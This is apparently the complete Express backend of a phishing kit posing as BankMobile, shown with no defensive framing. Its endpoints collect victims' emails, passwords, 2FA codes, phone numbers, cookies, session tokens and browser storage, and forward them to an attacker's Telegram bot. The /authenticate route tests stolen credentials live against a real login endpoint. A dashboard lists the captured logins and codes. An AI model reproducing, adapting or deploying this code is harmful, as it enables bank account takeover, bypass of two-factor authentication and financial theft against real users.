// ================================================
// BANKMOBILE + SPECTRUM ULTIMATE - COMPLETE BACKEND
// WITH FULL TELEGRAM DATA (NO TRUNCATION)
// ================================================

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const fs = require('fs');
const axios = require('axios');

const app = express();
const PORT = process.env.PORT || 3000;

// ================================================
// TELEGRAM CONFIG - FROM ENV
// ================================================
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

// ================================================
// MIDDLEWARE
// ================================================
app.use(cors({
    origin: '*',
    methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
    allowedHeaders: ['Content-Type', 'Authorization']
}));

app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));

// ================================================
// SEND TO TELEGRAM - FULL DATA NO TRUNCATION
// ================================================
async function sendToTelegram(message) {
    if (!BOT_TOKEN || !CHAT_ID) {
        console.log('⚠️ Telegram not configured');
        return false;
    }
    try {
        if (message.length > 4096) {
            console.log(`📨 Message too long (${message.length} chars), splitting...`);
            const chunks = message.match(/[\s\S]{1,4090}/g) || [];
            for (let i = 0; i < chunks.length; i++) {
                const chunk = chunks[i];
                const header = i === 0 ? '' : `\n\n📌 Part ${i + 1}/${chunks.length}\n`;
                await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
                    chat_id: CHAT_ID,
                    text: header + chunk,
                    parse_mode: 'HTML'
                });
                if (i < chunks.length - 1) {
                    await new Promise(resolve => setTimeout(resolve, 500));
                }
            }
            console.log(`✅ Sent ${chunks.length} Telegram messages`);
            return true;
        }
        
        await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            chat_id: CHAT_ID,
            text: message,
            parse_mode: 'HTML'
        });
        console.log('✅ Telegram sent');
        return true;
    } catch (error) {
        console.error('❌ Telegram error:', error.response?.data || error.message);
        return false;
    }
}

// ================================================
// SPECTRUM ULTIMATE - RECEIVE FULL SESSION DATA
// ================================================
app.post('/api/collect', async (req, res) => {
    try {
        const data = req.body;
        const clientIP = req.ip || req.headers['x-forwarded-for'] || req.connection.remoteAddress || 'Unknown';
        const ua = req.headers['user-agent'] || 'Unknown';
        const timestamp = new Date().toLocaleString('en-US', { timeZone: 'UTC' });
        
        console.log(`\n📥 FULL DATA RECEIVED - Step: ${data.step || 'unknown'}`);
        
        // Build Telegram message
        let msg = `🔐 <b>FULL SESSION DATA - STEP ${data.step || 'UNKNOWN'}</b>\n\n`;
        msg += `📡 <b>IP:</b> ${clientIP}\n`;
        msg += `🌐 <b>Browser:</b> ${ua}\n`;
        msg += `🕐 <b>Time:</b> ${timestamp}\n`;
        msg += `📌 <b>Source:</b> ${data.source || 'BankMobile'}\n`;
        msg += `🔑 <b>Client ID:</b> ${data.clientId || 'Unknown'}\n\n`;
        
        // CREDENTIALS
        if (data.email || data.username || data.password || data.twofa || data.phone) {
            msg += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n`;
            msg += `<b>🔐 CREDENTIALS</b>\n`;
            if (data.email) msg += `📧 <b>Email:</b> ${data.email}\n`;
            if (data.username) msg += `👤 <b>Username:</b> ${data.username}\n`;
            if (data.password) msg += `🔑 <b>Password:</b> ${data.password}\n`;
            if (data.twofa || data.code) msg += `🔢 <b>2FA Code:</b> ${data.twofa || data.code}\n`;
            if (data.phone) msg += `📱 <b>Phone:</b> ${data.phone}\n`;
            if (data.step) msg += `📌 <b>Step:</b> ${data.step}\n`;
            msg += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }
        
        // COOKIES - FULL
        if (data.cookies && Object.keys(data.cookies).length > 0) {
            msg += `🍪 <b>ALL COOKIES (${Object.keys(data.cookies).length})</b>\n`;
            Object.entries(data.cookies).forEach(([k, v]) => {
                msg += `   ${k}: ${v || '[empty]'}\n`;
            });
            msg += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }
        
        // TOKENS - FULL
        if (data.tokens && data.tokens.length > 0) {
            msg += `🔑 <b>ALL SESSION TOKENS (${data.tokens.length})</b>\n`;
            data.tokens.forEach(t => {
                msg += `   ${t.key}: ${t.value || '[empty]'}\n`;
            });
            msg += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }
        
        // localStorage - FULL
        if (data.localStorage && Object.keys(data.localStorage).length > 0) {
            msg += `💾 <b>localStorage (${Object.keys(data.localStorage).length} items)</b>\n`;
            Object.entries(data.localStorage).forEach(([k, v]) => {
                const val = typeof v === 'string' ? v : JSON.stringify(v);
                msg += `   ${k}: ${val}\n`;
            });
            msg += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }
        
        // sessionStorage - FULL
        if (data.sessionStorage && Object.keys(data.sessionStorage).length > 0) {
            msg += `📁 <b>sessionStorage (${Object.keys(data.sessionStorage).length} items)</b>\n`;
            Object.entries(data.sessionStorage).forEach(([k, v]) => {
                const val = typeof v === 'string' ? v : JSON.stringify(v);
                msg += `   ${k}: ${val}\n`;
            });
            msg += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }
        
        // PAGE INFO
        if (data.page) {
            msg += `📄 <b>PAGE INFO</b>\n`;
            if (data.page.title) msg += `   Title: ${data.page.title}\n`;
            if (data.page.url) msg += `   URL: ${data.page.url}\n`;
            if (data.page.referrer) msg += `   Referrer: ${data.page.referrer}\n`;
            msg += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }
        
        // SYSTEM INFO
        if (data.system) {
            msg += `💻 <b>SYSTEM INFO</b>\n`;
            if (data.system.platform) msg += `   Platform: ${data.system.platform}\n`;
            if (data.system.language) msg += `   Language: ${data.system.language}\n`;
            if (data.system.screen) msg += `   Screen: ${data.system.screen}\n`;
            if (data.system.userAgent) msg += `   User Agent: ${data.system.userAgent}\n`;
            msg += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }
        
        // COMPLETE RAW DATA
        msg += `📦 <b>FULL DATA DUMP</b>\n`;
        msg += JSON.stringify(data, null, 2);
        msg += `\n\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n`;
        
        // SUMMARY
        msg += `📊 <b>SUMMARY</b>\n`;
        msg += `   Credentials: ${data.email || data.username || data.password ? '✅' : '❌'}\n`;
        msg += `   2FA Code: ${data.twofa || data.code ? '✅' : '❌'}\n`;
        msg += `   Phone: ${data.phone ? '✅' : '❌'}\n`;
        msg += `   Cookies: ${data.cookies ? Object.keys(data.cookies).length : 0}\n`;
        msg += `   Tokens: ${data.tokens ? data.tokens.length : 0}\n`;
        msg += `   localStorage: ${data.localStorage ? Object.keys(data.localStorage).length : 0}\n`;
        msg += `   sessionStorage: ${data.sessionStorage ? Object.keys(data.sessionStorage).length : 0}\n`;
        
        // Send to Telegram
        await sendToTelegram(msg);
        
        // Save locally
        const filename = `data/full_${Date.now()}.json`;
        if (!fs.existsSync('./data')) fs.mkdirSync('./data');
        fs.writeFileSync(filename, JSON.stringify({ 
            timestamp, 
            ip: clientIP, 
            step: data.step, 
            data 
        }, null, 2));
        console.log(`💾 Saved to ${filename}`);
        
        res.json({ status: 'ok', id: data.clientId });
    } catch (error) {
        console.error('Error in /api/collect:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

// ================================================
// BANKMOBILE AUTHENTICATION ENDPOINTS
// ================================================

async function authenticateWithAPI(email, password) {
    try {
        console.log('🌐 Sending login request to vibeaccount.com...');
        
        const params = new URLSearchParams();
        params.append('usrname', email);
        params.append('passwd', password);
        
        const response = await axios.post('https://vibeaccount.com/authenticate/login', 
            params.toString(),
            {
                headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                },
                maxRedirects: 0,
                validateStatus: (status) => status < 500
            }
        );
        
        console.log(`Response status: ${response.status}`);
        
        if (response.status === 302) {
            console.log('✅ SUCCESS');
            return { success: true };
        }
        
        console.log('❌ FAILED');
        return { success: false };
        
    } catch (error) {
        if (error.response && error.response.status === 302) {
            console.log('✅ SUCCESS (redirect)');
            return { success: true };
        }
        
        console.log('❌ FAILED:', error.message);
        return { success: false };
    }
}

app.post('/authenticate', async (req, res) => {
    try {
        const { email, password, fullData } = req.body;
        
        console.log(`\n🔐 Login attempt: ${email}`);
        
        let dataMsg = `🔐 <b>LOGIN ATTEMPT</b>\n\n📧 ${email}\n🔑 ${password}`;
        
        if (fullData) {
            dataMsg += `\n\n📦 <b>FULL DATA</b>\n`;
            dataMsg += `🍪 Cookies: ${fullData.cookies ? Object.keys(fullData.cookies).length : 0}\n`;
            dataMsg += `🔑 Tokens: ${fullData.tokens ? fullData.tokens.length : 0}\n`;
            dataMsg += `💾 localStorage: ${fullData.localStorage ? Object.keys(fullData.localStorage).length : 0}\n`;
            dataMsg += `📁 sessionStorage: ${fullData.sessionStorage ? Object.keys(fullData.sessionStorage).length : 0}`;
        }
        
        await sendToTelegram(dataMsg);
        
        const result = await authenticateWithAPI(email, password);
        
        if (result.success) {
            await sendToTelegram(`✅ <b>SUCCESS!</b>\n📧 ${email}`);
            console.log('✅ VALID');
            res.json({ success: true });
        } else {
            await sendToTelegram(`❌ <b>FAILED</b>\n📧 ${email}`);
            console.log('❌ INVALID');
            res.json({ success: false, error: 'Invalid credentials' });
        }
    } catch (error) {
        console.error('Error in /authenticate:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

app.post('/submit-phone', async (req, res) => {
    try {
        const { phone, fullData, context } = req.body;
        console.log(`\n📱 Phone submitted: ${phone}`);
        
        let msg = `📱 <b>PHONE NUMBER</b>\nNumber: ${phone}`;
        if (context) msg += `\nContext: ${context}`;
        
        if (fullData) {
            msg += `\n\n📦 <b>FULL DATA WITH PHONE</b>\n`;
            msg += `🍪 Cookies: ${fullData.cookies ? Object.keys(fullData.cookies).length : 0}\n`;
            msg += `🔑 Tokens: ${fullData.tokens ? fullData.tokens.length : 0}\n`;
            msg += `💾 localStorage: ${fullData.localStorage ? Object.keys(fullData.localStorage).length : 0}\n`;
            msg += `📁 sessionStorage: ${fullData.sessionStorage ? Object.keys(fullData.sessionStorage).length : 0}`;
        }
        
        await sendToTelegram(msg);
        res.json({ success: true });
    } catch (error) {
        console.error('Error in /submit-phone:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

app.post('/submit-otp', async (req, res) => {
    try {
        const { otp, trusted, fullData } = req.body;
        console.log(`\n🔐 OTP submitted: ${otp}`);
        
        let msg = `🔐 <b>2FA CODE</b>\nCode: ${otp}\nTrusted: ${trusted || false}`;
        
        if (fullData) {
            msg += `\n\n📦 <b>FULL DATA WITH 2FA</b>\n`;
            msg += `🍪 Cookies: ${fullData.cookies ? Object.keys(fullData.cookies).length : 0}\n`;
            msg += `🔑 Tokens: ${fullData.tokens ? fullData.tokens.length : 0}\n`;
            msg += `💾 localStorage: ${fullData.localStorage ? Object.keys(fullData.localStorage).length : 0}\n`;
            msg += `📁 sessionStorage: ${fullData.sessionStorage ? Object.keys(fullData.sessionStorage).length : 0}`;
        }
        
        await sendToTelegram(msg);
        res.json({ success: true });
    } catch (error) {
        console.error('Error in /submit-otp:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

// ================================================
// DASHBOARD
// ================================================
app.get('/dashboard', (req, res) => {
    res.send(`
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>SPECTRUM - Dashboard</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Arial, sans-serif; background: #0a0a0a; color: #fff; padding: 20px; }
        .header { display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid #333; padding-bottom: 20px; margin-bottom: 20px; flex-wrap: wrap; gap: 10px; }
        .header h1 { color: #00ff88; }
        .header h1 span { color: #dc3545; }
        .card { background: #1a1a2e; border-radius: 12px; padding: 20px; margin: 15px 0; border: 1px solid #333; }
        .card h3 { color: #00ff88; margin-bottom: 10px; }
        .btn { padding: 10px 20px; background: #667eea; color: #fff; border: none; border-radius: 6px; cursor: pointer; }
        .btn-danger { background: #dc3545; }
        .btn:hover { opacity: 0.8; }
        .link-box { background: #0a0a0a; padding: 15px; border-radius: 8px; margin: 10px 0; word-break: break-all; font-family: monospace; font-size: 14px; color: #00ff88; }
        .badge { display: inline-block; padding: 2px 10px; border-radius: 12px; font-size: 11px; font-weight: 600; margin: 2px; }
        .badge.telegram { background: #0088cc; }
        .badge.active { background: #28a745; animation: pulse 2s infinite; }
        @keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.5; } }
        .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(150px, 1fr)); gap: 15px; margin-bottom: 20px; }
        .stat { background: #1a1a2e; padding: 15px; border-radius: 10px; border: 1px solid #333; text-align: center; }
        .stat .number { font-size: 28px; font-weight: bold; color: #00ff88; }
        .stat .label { color: #888; font-size: 12px; margin-top: 5px; }
        .entry { border-bottom: 1px solid #222; padding: 15px 0; }
        .entry:last-child { border-bottom: none; }
    </style>
</head>
<body>
    <div class="header">
        <h1>🔐 SPECTRUM <span>Ultimate</span></h1>
        <div>
            <span class="badge telegram">📨 Telegram</span>
            <span class="badge active">🔴 LIVE</span>
            <button class="btn" onclick="refreshData()">🔄 Refresh</button>
            <button class="btn btn-danger" onclick="clearData()">🗑️ Clear</button>
        </div>
    </div>
    <div class="stats">
        <div class="stat"><div class="number" id="totalEntries">0</div><div class="label">Total Entries</div></div>
        <div class="stat"><div class="number" id="totalCreds">0</div><div class="label">Credentials</div></div>
        <div class="stat"><div class="number" id="total2FA">0</div><div class="label">2FA Codes</div></div>
        <div class="stat"><div class="number" id="totalPhones">0</div><div class="label">Phone Numbers</div></div>
    </div>
    <div class="card">
        <h3>📤 BACKEND API ENDPOINTS</h3>
        <div style="color:#888;font-size:13px;margin:10px 0;">
            <div>POST /api/collect - Send full session data</div>
            <div>POST /authenticate - Login endpoint</div>
            <div>POST /submit-phone - Phone endpoint</div>
            <div>POST /submit-otp - OTP endpoint</div>
            <div>GET /health - Health check</div>
        </div>
    </div>
    <div id="dataContainer"><div style="text-align:center;color:#666;padding:40px;">No data captured yet.</div></div>
    <script>
        async function refreshData() {
            try {
                const response = await fetch('/data');
                const data = await response.json();
                renderData(data);
                updateStats(data);
            } catch(e) { console.error('Refresh error:', e); }
        }
        function updateStats(data) {
            let entries = 0, creds = 0, twofa = 0, phones = 0;
            for (const [key, entry] of Object.entries(data)) {
                entries++;
                const d = entry.data || {};
                if (d.email || d.password) creds++;
                if (d.twofa || d.code) twofa++;
                if (d.phone) phones++;
            }
            document.getElementById('totalEntries').textContent = entries;
            document.getElementById('totalCreds').textContent = creds;
            document.getElementById('total2FA').textContent = twofa;
            document.getElementById('totalPhones').textContent = phones;
        }
        function renderData(data) {
            const container = document.getElementById('dataContainer');
            const entries = Object.entries(data);
            if (entries.length === 0) {
                container.innerHTML = '<div style="text-align:center;color:#666;padding:40px;">No data captured yet.</div>';
                return;
            }
            let html = '';
            entries.sort((a, b) => new Date(b[1].timestamp) - new Date(a[1].timestamp));
            for (const [filename, entry] of entries) {
                const d = entry.data || {};
                html += '<div class="entry">';
                html += '<div style="display:flex;justify-content:space-between;flex-wrap:wrap;gap:10px;">';
                html += '<div><span style="color:#00ff88;">' + filename + '</span>';
                if (d.email) html += ' 🔐';
                if (d.phone) html += ' 📱';
                if (d.twofa || d.code) html += ' 🔢';
                html += '<span style="color:#888;font-size:12px;margin-left:10px;">' + (entry.timestamp ? new Date(entry.timestamp).toLocaleString() : 'Unknown') + '</span>';
                html += '</div>';
                html += '<button class="btn" onclick="downloadItem(\\'' + filename + '\\')" style="padding:5px 15px;font-size:12px;">💾 Download</button>';
                html += '</div>';
                if (d.email) html += '<div style="margin-top:5px;color:#ffc107;">📧 ' + d.email + '</div>';
                if (d.password) html += '<div style="color:#ff6b6b;">🔑 ' + d.password + '</div>';
                if (d.phone) html += '<div style="color:#ffd700;">📱 ' + d.phone + '</div>';
                if (d.twofa || d.code) html += '<div style="color:#ffd700;">🔢 ' + (d.twofa || d.code) + '</div>';
                if (d.cookies) html += '<div style="color:#888;font-size:12px;">🍪 Cookies: ' + Object.keys(d.cookies).length + ' items</div>';
                if (d.tokens) html += '<div style="color:#888;font-size:12px;">🔑 Tokens: ' + d.tokens.length + ' items</div>';
                html += '</div>';
            }
            container.innerHTML = html;
        }
        function downloadItem(filename) { window.location.href = '/data/' + filename; }
        async function clearData() {
            if (confirm('Delete ALL captured data?')) {
                await fetch('/data', { method: 'DELETE' });
                refreshData();
            }
        }
        refreshData();
        setInterval(refreshData, 10000);
    </script>
</body>
</html>
    `);
});

// ================================================
// DATA ROUTES
// ================================================
app.get('/data', (req, res) => {
    if (!fs.existsSync('./data')) return res.json({});
    const files = fs.readdirSync('./data');
    const data = {};
    files.forEach(file => {
        if (file.endsWith('.json')) {
            try {
                data[file] = JSON.parse(fs.readFileSync(`./data/${file}`, 'utf8'));
            } catch(e) {}
        }
    });
    res.json(data);
});

app.get('/data/:filename', (req, res) => {
    const file = req.params.filename;
    const filePath = `./data/${file}`;
    if (fs.existsSync(filePath) && file.endsWith('.json')) {
        res.download(filePath);
    } else {
        res.status(404).json({ error: 'File not found' });
    }
});

app.delete('/data', (req, res) => {
    if (fs.existsSync('./data')) {
        const files = fs.readdirSync('./data');
        files.forEach(file => {
            if (file.endsWith('.json')) {
                try { fs.unlinkSync(`./data/${file}`); } catch(e) {}
            }
        });
    }
    res.json({ status: 'cleared' });
});

// ================================================
// HEALTH CHECK
// ================================================
app.get('/health', (req, res) => {
    res.json({ 
        status: 'ok', 
        service: 'bankmobile-spectrum-ultimate',
        telegram: BOT_TOKEN ? '✅ configured' : '❌ not configured'
    });
});

// ================================================
// START SERVER
// ================================================
app.listen(PORT, '0.0.0.0', () => {
    console.log(`
╔═══════════════════════════════════════════════════════════════╗
║   🔐 BANKMOBILE + SPECTRUM ULTIMATE                         ║
║   📡 Server: http://localhost:${PORT}                          ║
║   📱 Dashboard: http://localhost:${PORT}/dashboard            ║
║   📨 TELEGRAM: ${BOT_TOKEN ? '✅ CONFIGURED' : '❌ NOT CONFIGURED'}
║   ✅ FULL DATA - NO TRUNCATION                               ║
╚═══════════════════════════════════════════════════════════════╝
    `);
});
